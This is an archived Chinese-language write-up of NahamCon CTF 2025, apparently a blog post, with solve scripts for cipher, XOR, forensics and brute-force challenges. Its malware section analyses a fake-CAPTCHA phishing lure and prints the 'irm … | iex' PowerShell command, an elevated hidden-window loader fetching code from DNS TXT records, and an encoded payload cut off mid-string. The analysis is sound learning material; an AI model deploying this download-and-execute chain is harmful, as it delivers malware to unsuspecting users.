---
title: NahamCon CTF 2025
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/NahamConCTF2025
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: NahamCon CTF 2025 writeup covering client-side validation bypass using Caesar/Vigenère ciphers, hex data reconstruction
  to ZIP, automated paging for flag extrac...
license: 版权归原作者所有
content_hash: sha256:aeae423068db621d4de3673765432a6ae9b31605fe2f379ff0a4123d5f454713
---

> **原文标题**：NahamCon CTF 2025
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/NahamConCTF2025>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Warmups

## Naham-Commencement 2025

### Challenge

> Author: @HuskyHacks
>
> Welcome, Naham-Hacker Class of 2025! This challenge is your official CTF opening ceremony. Enjoy the CTF, play fair, play smart, and get those flags! BEGIN! 📯
>
> (True story: NahamSec originally contracted me to built the actual NahamCon site. I showed this to him as a prototype and he said “you know, let’s actually move you to the CTF dev team…”)
>
> **NOTE, we have noticed an odd gimmick with this challenge — if you seem to repeatedly see a message `An error occurred while processing your request.`, try changing how you connect to the Internet in case any provider oddities are getting in the way.**

### Solution

前端校验账号密码，所以检查js

javascript

```javascript
1function a(t) {
2    let r = '';
3    for (let i = 0; i < t.length; i++) {
4        const c = t[i];
5        if (/[a-zA-Z]/.test(c)) {
6            const d = c.charCodeAt(0);
7            const o = (d >= 97) ? 97 : 65;
8            const x = (d - o + 16) % 26 + o;
9            r += String.fromCharCode(x);
10        } else {
11            r += c;
12        }
13    }
14    return r;
15}
16
17function b(t, k) {
18    let r = '';
19    let j = 0;
20    for (let i = 0; i < t.length; i++) {
21        const c = t[i];
22        if (/[a-zA-Z]/.test(c)) {
23            const u = c === c.toUpperCase();
24            const l = c.toLowerCase();
25            const d = l.charCodeAt(0) - 97;
26            const m = k[j % k.length].toLowerCase();
27            const n = m.charCodeAt(0) - 97;
28            const e = (d + n) % 26;
29            let f = String.fromCharCode(e + 97);
30            if (u) {
31                f = f.toUpperCase();
32            }
33            r += f;
34            j++;
35        } else {
36            r += c;
37        }
38    }
39    return r;
40}
41
42function c(s) {
43    return btoa(s);
44}
45
46document.addEventListener('DOMContentLoaded', function () {
47    const x1 = "dqxqcius";
48    const x2 = "YeaTtgUnzezBqiwa2025";
49    const x3 = "ZHF4cWNpdXM=";
50    const k = "nahamcon";
51
52
53    const f = document.getElementById('loginForm');
54    const u = document.getElementById('username');
55    const p = document.getElementById('password');
56    const s = document.getElementById('spinner');
57    const d = document.getElementById('result');
58
59    f.addEventListener('submit', function (e) {
60        e.preventDefault();
61
62        const q = u.value;
63        const w = p.value;
64
65
66        const q1 = a(q);
67
68        const w1 = b(w, k);
69
70        if (q1 !== x1 || w1 !== x2) {
71            d.textContent = "Access denied. Client-side validation failed. Try again.";
72            d.className = "error";
73            d.style.display = "block";
74            return;
75        }
76
77        s.style.display = "block";
78        d.style.display = "none";
79
80        const g = new FormData();
81        g.append('username', q);
82        g.append('password', w);
83
84        fetch('/login', {
85            method: 'POST',
86            body: g
87        })
88            .then(h => h.json())
89            .then(z => {
90                s.style.display = "none";
91                d.style.display = "block";
92
93                if (z.success) {
94                    console.log("🎉 Server authentication successful!");
95                    d.innerHTML = `
96                    <p>${z.message}</p>
97                    <p class="flag">🙌🎉${z.flag}🎉🙌</p>
98                `;
99                    d.className = "success";
100                } else {
101                    console.log("❌ Server authentication failed");
102                    d.textContent = z.message;
103                    d.className = "error";
104                }
105            })
106            .catch(err => {
107                console.error("🚨 Network error:", err);
108                s.style.display = "none";
109                d.style.display = "block";
110                d.textContent = "An error occurred while processing your request.";
111                d.className = "error";
112            });
113    });
114
115});
```

观察代码发现username和password分别是凯撒加密和维吉尼亚加密，用厨子解一下就行

![NahamConCTF2025-1](./images/01.webp)

![NahamConCTF2025-2](./images/02.webp)

![NahamConCTF2025-3](./images/03.webp)

flag

```
🚩flag{c419dfe3a0a621edc0150a133bb7a34c}
```

## Screenshot

### Challenge

> Author: @John Hammond
>
> Oh shoot! I accidentally took a screenshot just as I accidentally opened the dump of a `flag.zip` file in a text editor! Whoopsies, what a crazy accidental accident that just accidented!
>
> Well anyway, I think I remember the password was just **`password`**!

![NahamConCTF2025-4](./images/04.webp)

### Solution

用Python输出为`.zip`压缩包

python

```python
1data = '''504b 0304 3300 0100 6300 2f02 b55a 0000
20000 4300 0000 2700 0000 0800 0b00 666c
36167 2e74 7874 0199 0700 0200 4145 0300
4003d 42ff d1b3 5f95 0314 24f6 8b65 c3f5
57669 f14e 8df0 003f e240 b3ac 3364 859e
64c2d bc3c 36f2 d4ac c403 7613 85af e4e3
7f90f bd29 d91b 614b a2c6 efde 11b7 1bcc
8907a 72ed 504b 0102 3f03 3300 0100 6300
92f02 b55a 0000 0000 4300 0000 2700 0000
100800 2f00 0000 0000 0000 2080 b481 0000
110000 666c 6167 2e74 7874 0a00 2000 0000
120000 0100 1800 8213 8543 07ca db01 0000
130000 0000 0000 0000 0000 0000 0000 0199
140700 0200 4145 0300 0050 4b05 0600 0000
150001 0001 0065 0000 0074 0000 00'''
16
17binary_data = bytearray()
18
19for line in data.splitlines():
20    hex_str = line.replace(' ', '')
21    for i in range(0, len(hex_str), 2):
22        byte_str = hex_str[i:i+2]
23        binary_data.append(int(byte_str, 16))
24
25with open("flag.zip", "wb") as f:
26    f.write(binary_data)
```

根据题目描述可知解压密码是`password`，解压得到flag

flag

```
🚩flag{907e5bb257cd5fc818e88a13622f3d46}
```

## The Oddyssey

### Challenge

> Author: @HuskyHacks
>
> Remember reading The Odyssey in high school? Well I sure don’t, because I never did my homework. But I really wanted to get back into the classics and give it a fair shake. The problem is I have a fourth grade reading level and that book is waaaaaay too long.
>
> To solve this, I made a server that reads out tiny chunks of The Odyssey, one at a time, so I can take my time reading it! How is Odysseus gonna get himself out of this one?

### Solution

自动翻页，正则匹配flag并输出

python

```python
1from pwn import *
2import re
3import time
4
5r = remote("challenge.nahamcon.com", 32225)
6
7while True:
8    data = r.recv(timeout=1).decode('utf-8', errors='ignore')
9    print(data)
10
11    flag_match = re.search(r'flag\{.*?\}', data)
12    if flag_match:
13        print(flag_match.group(0))
14        break
15
16    if "Press enter to continue..." in data:
17        r.send(b"\n")
18
19    time.sleep(0.1)
```

![NahamConCTF2025-5](./images/05.webp)

flag

```
🚩flag{0b51aae6b09b85d1bb13b0b8c3003a6a}
```

## Free Flags!

### Challenge

> Author: @John Hammond
>
> WOW!! Look at all these free flags!!
>
> But… wait a second… only one of them is right??
>
> **NOTE, bruteforcing flag submissions is still not permitted.** I will put a “max attempts” limit on this challenge at 1:00 PM Pacific to stop participants from automating submissions. There is only one correct flag, you can find a needle in a haystack if you really know what you are looking for.

### Solution

从规则找到如下内容：

text

```
1Flag Format
2Flags for this competition will follow the format: flag\{[0-9a-f]{32}\}. That means a flag{} wrapper with a 32-character lowercase hex string inside—basically something that looks like an MD5 hash. And yes, there may or may not be one right here on this page...
```

正则匹配

python

```python
1import re
2
3file_path = r"E:\Downloads\free_flags.txt"
4pattern = r'flag\{[0-9a-f]{32}\}'
5
6matches = []
7
8with open(file_path, 'r', encoding='utf-8') as file:
9    for line in file:
10        found = re.findall(pattern, line)
11        matches.extend(found)
12
13for match in matches:
14    print(match)
```

flag

```
🚩flag{ae6b6fb0686ec594652afe9eb6088167}
```

# Miscellaneous

## The Martian

### Challenge

> Author: @John Hammond
>
> Wow, this file looks like it’s from outta this world!

### Solution

用binwalk提取出多个`.bz2`的压缩包文件，解压`34.bz2`得到`34`，给它加上`.jpg`后缀得到含有flag的图像

![NahamConCTF2025-6](./images/06.webp)

flag

```
🚩flag{0db031ac265b3e6538aff0d9f456004f}
```

## Flagdle

### Challenge

> Author: @HuskyHacks
>
> Wordle? I sleep. Too easy.
>
> 32 character Wordle? Now we’re cooking with gas!

### Solution

爆破

python

```python
1import requests
2import time
3
4def solve_flag_guesser():
5    url = "http://challenge.nahamcon.com:31230/guess"
6    charset = "abcdef0123456789"
7    flag_content_length = 32
8
9    known_flag_chars = ['_'] * flag_content_length
10
11    print(f"[*] Starting flag brute-force against: {url}")
12    print(f"[*] Character set: '{charset}'")
13    print(f"[*] Expected flag content length: {flag_content_length}")
14    print("-" * 40)
15
16    for char_to_test in charset:
17        guess_content = char_to_test * flag_content_length
18        full_guess_payload = f"flag{{{guess_content}}}"
19
20        print(f"\n[+] Testing with character: '{char_to_test}'")
21        print(f"    Sending guess: {full_guess_payload}")
22
23        response = requests.post(url, json={"guess": full_guess_payload}, timeout=15)
24        data = response.json()
25
26        feedback_squares = data['result']
27        print(f"    Received feedback: {feedback_squares}")
28
29        for i in range(min(len(feedback_squares), flag_content_length)):
30            if feedback_squares[i] == '🟩':
31                if known_flag_chars[i] == '_':
32                    known_flag_chars[i] = char_to_test
33                    print(f"    [*] Found: Position {i} is '{char_to_test}'")
34                elif known_flag_chars[i] != char_to_test:
35                    print(f"    [!] Warning: Position {i} was already determined as '{known_flag_chars[i]}', "
36                          f"but feedback for '{char_to_test}' also shows green. "
37                          f"Keeping the first found character: '{known_flag_chars[i]}'.")
38
39        current_progress = "".join(known_flag_chars)
40        print(f"    Current flag status: flag{{{current_progress}}}")
41
42        time.sleep(0.1)
43
44    print("-" * 40)
45    print("\n[*] Brute-force complete.")
46
47    final_flag_content = "".join(known_flag_chars)
48    final_flag = f"flag{{{final_flag_content}}}"
49
50    if '_' in final_flag_content:
51        unknown_indices = [i for i, char_val in enumerate(known_flag_chars) if char_val == '_']
52        print(f"[!] Warning: Some characters in the flag could not be determined.")
53        print(f"    Unknown positions (0-indexed): {unknown_indices}")
54
55    print(f"\n🏁 Reconstructed Flag: {final_flag}")
56    return final_flag
57
58if __name__ == '__main__':
59    retrieved_flag = solve_flag_guesser()
```

输出：

text

```
1[*] Starting flag brute-force against: http://challenge.nahamcon.com:31230/guess
2[*] Character set: 'abcdef0123456789'
3[*] Expected flag content length: 32
4----------------------------------------
5
6[+] Testing with character: 'a'
7    Sending guess: flag{aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa}
8    Received feedback: ⬛⬛⬛⬛⬛⬛⬛⬛🟩⬛⬛⬛⬛⬛⬛⬛⬛🟩⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛
9    [*] Found: Position 8 is 'a'
10    [*] Found: Position 17 is 'a'
11    Current flag status: flag{________a________a______________}
12
13[+] Testing with character: 'b'
14    Sending guess: flag{bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb}
15    Received feedback: 🟩⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛🟩⬛⬛⬛🟩⬛⬛⬛⬛⬛⬛🟩⬛⬛⬛⬛⬛⬛⬛⬛
16    [*] Found: Position 0 is 'b'
17    [*] Found: Position 12 is 'b'
18    [*] Found: Position 16 is 'b'
19    [*] Found: Position 23 is 'b'
20    Current flag status: flag{b_______a___b___ba_____b________}
21
22[+] Testing with character: 'c'
23    Sending guess: flag{cccccccccccccccccccccccccccccccc}
24    Received feedback: ⬛⬛🟩⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛🟩⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛🟩⬛
25    [*] Found: Position 2 is 'c'
26    [*] Found: Position 14 is 'c'
27    [*] Found: Position 30 is 'c'
28    Current flag status: flag{b_c_____a___b_c_ba_____b______c_}
29
30[+] Testing with character: 'd'
31    Sending guess: flag{dddddddddddddddddddddddddddddddd}
32    Received feedback: ⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛🟩⬛⬛⬛⬛⬛🟩⬛⬛⬛⬛⬛
33    [*] Found: Position 20 is 'd'
34    [*] Found: Position 26 is 'd'
35    Current flag status: flag{b_c_____a___b_c_ba__d__b__d___c_}
36
37[+] Testing with character: 'e'
38    Sending guess: flag{eeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee}
39    Received feedback: ⬛🟩⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛🟩⬛⬛🟩⬛⬛⬛⬛⬛⬛
40    [*] Found: Position 1 is 'e'
41    [*] Found: Position 22 is 'e'
42    [*] Found: Position 25 is 'e'
43    Current flag status: flag{bec_____a___b_c_ba__d_eb_ed___c_}
44
45[+] Testing with character: 'f'
46    Sending guess: flag{ffffffffffffffffffffffffffffffff}
47    Received feedback: ⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛
48    Current flag status: flag{bec_____a___b_c_ba__d_eb_ed___c_}
49
50[+] Testing with character: '0'
51    Sending guess: flag{00000000000000000000000000000000}
52    Received feedback: ⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛🟩⬛🟩⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛
53    [*] Found: Position 19 is '0'
54    [*] Found: Position 21 is '0'
55    Current flag status: flag{bec_____a___b_c_ba_0d0eb_ed___c_}
56
57[+] Testing with character: '1'
58    Sending guess: flag{11111111111111111111111111111111}
59    Received feedback: ⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛🟩⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛
60    [*] Found: Position 10 is '1'
61    Current flag status: flag{bec_____a_1_b_c_ba_0d0eb_ed___c_}
62
63[+] Testing with character: '2'
64    Sending guess: flag{22222222222222222222222222222222}
65    Received feedback: ⬛⬛⬛⬛🟩⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛🟩⬛⬛⬛⬛
66    [*] Found: Position 4 is '2'
67    [*] Found: Position 27 is '2'
68    Current flag status: flag{bec_2___a_1_b_c_ba_0d0eb_ed2__c_}
69
70[+] Testing with character: '3'
71    Sending guess: flag{33333333333333333333333333333333}
72    Received feedback: ⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛
73    Current flag status: flag{bec_2___a_1_b_c_ba_0d0eb_ed2__c_}
74
75[+] Testing with character: '4'
76    Sending guess: flag{44444444444444444444444444444444}
77    Received feedback: ⬛⬛⬛🟩⬛🟩⬛⬛⬛⬛⬛🟩⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛
78    [*] Found: Position 3 is '4'
79    [*] Found: Position 5 is '4'
80    [*] Found: Position 11 is '4'
81    Current flag status: flag{bec424__a_14b_c_ba_0d0eb_ed2__c_}
82
83[+] Testing with character: '5'
84    Sending guess: flag{55555555555555555555555555555555}
85    Received feedback: ⬛⬛⬛⬛⬛⬛⬛🟩⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛🟩⬛⬛🟩
86    [*] Found: Position 7 is '5'
87    [*] Found: Position 28 is '5'
88    [*] Found: Position 31 is '5'
89    Current flag status: flag{bec424_5a_14b_c_ba_0d0eb_ed25_c5}
90
91[+] Testing with character: '6'
92    Sending guess: flag{66666666666666666666666666666666}
93    Received feedback: ⬛⬛⬛⬛⬛⬛⬛⬛⬛🟩⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛
94    [*] Found: Position 9 is '6'
95    Current flag status: flag{bec424_5a614b_c_ba_0d0eb_ed25_c5}
96
97[+] Testing with character: '7'
98    Sending guess: flag{77777777777777777777777777777777}
99    Received feedback: ⬛⬛⬛⬛⬛⬛🟩⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛🟩⬛⬛⬛⬛⬛⬛⬛
100    [*] Found: Position 6 is '7'
101    [*] Found: Position 24 is '7'
102    Current flag status: flag{bec42475a614b_c_ba_0d0eb7ed25_c5}
103
104[+] Testing with character: '8'
105    Sending guess: flag{88888888888888888888888888888888}
106    Received feedback: ⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛🟩⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛🟩⬛⬛
107    [*] Found: Position 18 is '8'
108    [*] Found: Position 29 is '8'
109    Current flag status: flag{bec42475a614b_c_ba80d0eb7ed258c5}
110
111[+] Testing with character: '9'
112    Sending guess: flag{99999999999999999999999999999999}
113    Received feedback: ⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛🟩⬛🟩⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛
114    [*] Found: Position 13 is '9'
115    [*] Found: Position 15 is '9'
116    Current flag status: flag{bec42475a614b9c9ba80d0eb7ed258c5}
117----------------------------------------
118
119[*] Brute-force complete.
120
121🏁 Reconstructed Flag: flag{bec42475a614b9c9ba80d0eb7ed258c5}
```

flag

```
🚩flag{bec42475a614b9c9ba80d0eb7ed258c5}
```

# Cryptography

## Cryptoclock

### Challenge

> Author: @JohnHammond
>
> Just imagine it, *the Cryptoclock!!* Just like you’ve seen in the movies, a magical power to be able to manipulate the world’s numbers across time!!

python

```python
1#!/usr/bin/env python3
2import socket
3import threading
4import time
5import random
6import os
7from typing import Optional
8
9def encrypt(data: bytes, key: bytes) -> bytes:
10    """Encrypt data using XOR with the given key."""
11    return bytes(a ^ b for a, b in zip(data, key))
12
13def generate_key(length: int, seed: Optional[float] = None) -> bytes:
14    """Generate a random key of given length using the provided seed."""
15    if seed is not None:
16        random.seed(int(seed))
17    return bytes(random.randint(0, 255) for _ in range(length))
18
19def handle_client(client_socket: socket.socket):
20    """Handle individual client connections."""
21    try:
22        with open('flag.txt', 'rb') as f:
23            flag = f.read().strip()
24
25        current_time = int(time.time())
26        key = generate_key(len(flag), current_time)
27
28        encrypted_flag = encrypt(flag, key)
29
30        welcome_msg = b"Welcome to Cryptoclock!\n"
31        welcome_msg += b"The encrypted flag is: " + encrypted_flag.hex().encode() + b"\n"
32        welcome_msg += b"Enter text to encrypt (or 'quit' to exit):\n"
33        client_socket.send(welcome_msg)
34
35        while True:
36            data = client_socket.recv(1024).strip()
37            if not data:
38                break
39
40            if data.lower() == b'quit':
41                break
42
43            key = generate_key(len(data), current_time)
44            encrypted_data = encrypt(data, key)
45
46            response = b"Encrypted: " + encrypted_data.hex().encode() + b"\n"
47            client_socket.send(response)
48
49    except Exception as e:
50        print(f"Error handling client: {e}")
51    finally:
52        client_socket.close()
53
54def main():
55    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
56    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
57
58    server.bind(('0.0.0.0', 1337))
59    server.listen(5)
60
61    print("Server started on port 1337...")
62
63    try:
64        while True:
65            client_socket, addr = server.accept()
66            print(f"Accepted connection from {addr}")
67            client_thread = threading.Thread(target=handle_client, args=(client_socket,))
68            client_thread.start()
69    except KeyboardInterrupt:
70        print("\nShutting down server...")
71    finally:
72        server.close()
73
74if __name__ == "__main__":
75    main()
```

### Solution

python

```python
1from pwn import *
2
3def encrypt(data: bytes, key: bytes) -> bytes:
4    return bytes(a ^ b for a, b in zip(data, key))
5
6def solve():
7    HOST = "challenge.nahamcon.com"
8    PORT = 31721
9
10    context.log_level = 'info'
11
12    conn = remote(HOST, PORT)
13
14    conn.recvuntil(b"The encrypted flag is: ")
15    encrypted_flag_hex = conn.recvline().strip()
16    log.info(f"Received encrypted flag (hex): {encrypted_flag_hex.decode()}")
17
18    conn.recvuntil(b"Enter text to encrypt (or 'quit' to exit):\n")
19
20    encrypted_flag_bytes = bytes.fromhex(encrypted_flag_hex.decode())
21    flag_length = len(encrypted_flag_bytes)
22    log.info(f"Determined flag length: {flag_length}")
23
24    known_plaintext = b"A" * flag_length
25    log.info(f"Constructed known plaintext (e.g., 'AAA...'): {known_plaintext[:10]}... ({flag_length} bytes)")
26
27    conn.sendline(known_plaintext)
28    log.info("Sent known plaintext to the server.")
29
30    conn.recvuntil(b"Encrypted: ")
31    encrypted_known_plaintext_hex = conn.recvline().strip()
32    log.info(f"Received encrypted known plaintext (hex): {encrypted_known_plaintext_hex.decode()}")
33    encrypted_known_plaintext_bytes = bytes.fromhex(encrypted_known_plaintext_hex.decode())
34
35    temp_xor_result = encrypt(encrypted_flag_bytes, encrypted_known_plaintext_bytes)
36    decrypted_flag = encrypt(temp_xor_result, known_plaintext)
37
38    log.success(f"Decrypted flag: {decrypted_flag.decode()}")
39
40    conn.close()
41    log.info("Connection closed.")
42
43if __name__ == "__main__":
44    solve()
```

text

```
1[x] Opening connection to challenge.nahamcon.com on port 31721
2[x] Opening connection to challenge.nahamcon.com on port 31721: Trying 198.18.0.19
3[+] Opening connection to challenge.nahamcon.com on port 31721: Done
4[*] Received encrypted flag (hex): 29a10dac84eea434f2c642ecd8abd694e309b0fcc04bf54fc9a9cae7479cbb45a58b2303601f
5[*] Determined flag length: 38
6[*] Constructed known plaintext (e.g., 'AAA...'): b'AAAAAAAAAA'... (38 bytes)
7[*] Sent known plaintext to the server.
8[*] Received encrypted known plaintext (hex): 0e8c2d8abe9f804181e5629ca1daa7ed9b2b948be439d66cbdd8ee9334e8c23380f955701523
9[+] Decrypted flag: flag{0e42ba180089ce6e3bb50e52587d3724}
10[*] Closed connection to challenge.nahamcon.com port 31721
11[*] Connection closed.
```

flag

```
🚩flag{0e42ba180089ce6e3bb50e52587d3724}
```

# Forensics

## Puzzle Pieces

### Challenge

> Author: Nordgaren
>
> Well, I accidentally put the important data into a bunch of executables.
>
> It was fine, until my cat stepped on my keyboard and renamed them all!
>
> Can you help me recover the important data?

### Solution

逐个用010editor打开，在`zjav5i20Uqdp.exe`搜索到关键词`flag`

先按修改时间把程序从早到晚排序

逐个用IDA打开，按`Alt`+`T`搜索`off_1400193A8`，将后面的字符串记下，得到如下结果

> zjav5i20Uqdp.exe -> flag\n
> RSL30YP.exe -> {512\n
> lWmDFh.exe -> faff\n
> GM1z8JCY.exe -> 5e7d\n
> tETZLNWBfNDS.exe -> 89c9\n
> G6tE1a.exe -> b8bd\n
> 2w7JdChEy.exe -> 4b95\n
> VUlyMSY2V5R57.exe -> 17af\n
> NUcrnJqvd4bYdL.exe -> 9bfa\n
> bh9CdGYivv.exe -> a}

连起来得到flag

flag

```
🚩flag{512faff5e7d89c9b8bd4b9517af9bfaa}
```

# Malware

## Verification Clarification

### Challenge

> Author: @resume
>
> One of our users received an email asking them to provide extra verification to download a zip file, but they weren’t expecting to receive any files.
>
> Can you look into the verification link to see if it’s…phishy?
>
> **NOTE, if you visit this link below and it does not respond, try to make a connection in a different way. The challenge is functional and you *should* get a response.**
>
> [Captcha.zip](https://captcha.zip/)
>
> **WARNING: Please examine this challenge inside of a virtual machine for your own security. Upon invocation there is a real possibility that your VM may crash.**

### Solution

![NahamConCTF2025-7](./images/07.webp)

钓鱼网站，点击验证码后会给出下面的提示

![NahamConCTF2025-8](./images/08.webp)

此时剪贴板会被写入

text

```
1powershell -NoP -Ep Bypass -c irm captcha.zip/verify | iex # ✅ ''I am not a robot - reCAPTCHA Verification ID: 3511''
```

让我们逐个参数进行分析。

`powershell` ：启动 PowerShell 解释器。

`- NoP`：即 `- NoProfile` ，表示 **不加载用户配置文件（profile）** ，避免执行启动脚本。

`- Ep Bypass`： `- ExecutionPolicy Bypass` ，设置执行策略为 `Bypass`， **不阻止任何脚本运行** 。默认情况下，PowerShell 会阻止运行未签名的脚本，使用 `Bypass` 可以绕过这种限制。

`-c`：即`-Command`，后面跟着的是要执行的 PowerShell 命令字符串，在此处就是 `"irm captcha.zip/verify | iex"`。

`irm captcha.zip/verify`：

- `irm`：`Invoke-RestMethod` 的别名，从 URL `captcha.zip/verify` 获取内容
- 管道符 `|` 把上一步的结果传递给下一个命令
- `iex`：`Invoke-Expression` 的别名，把接收到的内容当作 PowerShell 命令来执行

`# ✅ ''I am not a robot - reCAPTCHA Verification ID: 3511''`：这是注释，并不会被执行，用于混淆视听的。

> 总结：这条命令的作用是启动一个无配置、允许执行任意脚本的 PowerShell 子进程，从 `captcha.zip/verify` 下载内容并直接执行。

因此下一步要做的是从 `captcha.zip/verify` 下载内容进行分析。

运行下面的指令将恶意脚本下载到桌面而不运行。

text

```
1powershell -NoP -Ep Bypass -c "irm captcha.zip/verify | Out-File ([Environment]::GetFolderPath('Desktop') + '\malicious_script.ps1')"
```

得到的`malicious_script.ps1`内容如下：

powershell

```powershell
1$d='aWV4IChbVGV4dC5FbmNvZGluZ106OlVURjguR2V0U3RyaW5nKFtDb252ZXJ0XTo6RnJvbUJhc2U2NFN0cmluZygoUmVzb2x2ZS1EbnNOYW1lIC1OYW1lIDVnbWx3LnB5cmNoZGF0YS5jb20gLVR5cGUgVFhUKS5TdHJpbmdzIC1qb2luICcnKSkp'
2$dn=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($d))
3(New-Object -ComObject Shell.Application).ShellExecute("powershell", "-NoP -Ep Bypass -c $dn", "", "runas", 0)
```

`$d`存储的是一段被base64编码后的字符串。

`$dn`存储的是`$d`解码后的结果，解码过程见[CyberChef](https://gchq.github.io/CyberChef/#recipe=From_Base64('A-Za-z0-9%2B/%3D',true,false)&input=YVdWNElDaGJWR1Y0ZEM1RmJtTnZaR2x1WjEwNk9sVlVSamd1UjJWMFUzUnlhVzVuS0Z0RGIyNTJaWEowWFRvNlJuSnZiVUpoYzJVMk5GTjBjbWx1Wnlnb1VtVnpiMngyWlMxRWJuTk9ZVzFsSUMxT1lXMWxJRFZuYld4M0xuQjVjbU5vWkdGMFlTNWpiMjBnTFZSNWNHVWdWRmhVS1M1VGRISnBibWR6SUMxcWIybHVJQ2NuS1NrcA)，解码结果如下：

powershell

```powershell
1iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String((Resolve-DnsName -Name 5gmlw.pyrchdata.com -Type TXT).Strings -join '')))
```

`(New-Object -ComObject Shell.Application).ShellExecute("powershell", "-NoP -Ep Bypass -c $dn", "", "runas", 0)`创建了一个 COM 对象 `Shell.Application`，使用`.ShellExecute()` 方法运行一个新的 PowerShell 进程：

- `"powershell"`：调用 PowerShell
- `"-NoP -Ep Bypass -c $dn"`：参数中 `-c` 表示执行 `$dn` 中的内容
- `"runas"`：以管理员权限运行
- `0`：隐藏窗口

接下来分析 `$dn` 中的内容。

`iex (...)`： `Invoke-Expression` ，把接收到的内容当作 PowerShell 命令来执行。

`[Text.Encoding]::UTF8.GetString(...)`：将字节数组转换为 UTF8 格式的字符串。

`[Convert]::FromBase64String(...)`：将拼接后的 Base64 字符串转换为字节数组（byte array）。

`Resolve-DnsName -Name 5gmlw.pyrchdata.com -Type TXT`：使用 `Resolve-DnsName` 查询域名 `5gmlw.pyrchdata.com` 的 **TXT 类型 DNS 记录** 。

`.Strings -join ''`：将所有返回的 TXT 字符串拼接成一个完整的 Base64 编码字符串。

> 总结：从 DNS 的 TXT 记录中获取一段 Base64 编码的内容，解码后直接执行。

因此下一步要做的是分析`5gmlw.pyrchdata.com`的TXT记录。

使用在线工具[TXT记录查询](https://helohub.com/txt/5gmlw.pyrchdata.com)进行查询，得到如下结果：

![NahamConCTF2025-9](./images/09.webp)

text

```
1KG5Fdy1vQmpFQ1QgIHNZc1RFbS5pby5jT21QUkVzU0lPTi5ERUZMQVRlc1RyRUFNKCBbSU8ubUVNT3JZc3RSZUFNXSBbU3lTdEVNLmNPbnZlcnRdOjpGck9tYmFTRTY0c3RyaU5HKCAnVFZScmM5bzZFUDBybW43Qm5tSVhrcEJKNHVFRDVkR1FHeDVqQ0tUTzVJTWZBcFRhbGtlV3VTUzkvZTkzand5a3pHaDNMYTJPemg2dFlOYUw0dHZoNGZYdUx1dnAvbTY0c05nWDI3NitmUFY3OS8yWHB0MXB0ZXZ3YSt2MkdMUlBVeFpqdzM3dnNSajZEbU5YcHkwTi8zclJPTS9mbnBFdTJpZWtxNXRqY0hPRXRJWnhMeTI0SHp2TWJ0aU5ydzNiSnBCdWQ5dW51S0F4ZmljVDAvaFlYZnpjUDl3L2lWNy9rVDVGaTh6OUpCME5acjhlM2dMNjZQd2FCS2xQd1RLNEl0dWpRV3ZCZXBJR0g1TnM5emJaMGN6MzViUVZmMHd1S1N3dnNXdDN5TWdHQWp0cTRIajlzd3l5c1h6NkVZblJPbndmMFdTMmFuWElyUVBkdVlqZTB5eXBWc01rbmFhejY5YUk0blZVM1daeEVlVFJxTE9JVXY4U2hEdFRNdTAxbFdOdGMrQXJ2Ymk2NW1YNFBaUDRBdTdkM2F0V2ZKOVRLUHN2WkpGS2VSUnAvc085SVQ5YWtubWlSRnBKWkp3UFhYM2dxTktrc3dNWG5tMXBBT3dXbEVYQjg0dUg4MFdBTkZZcXJqbHFERlZJZHE1NENqSkZKdnNPMWlzRlhaWmxpWlM1dzdDbXd0Mml6L2cyckxhZ0ZqNDZyUHhFekVGZmFHR0sydkFCeHozaG1wWU9xK09sazVCTGV0MFFLWkNaZTNTdjVCZHBpaFVhYnNaMStiNkFQSFV5NW5BS3poRElpc0NhRzJLOUJMTnh6aFhmY04rTkRTejNDbWdUOFUxWTV0VTNuTHlNdW1VdWhVWThVOWllQ2xUcVly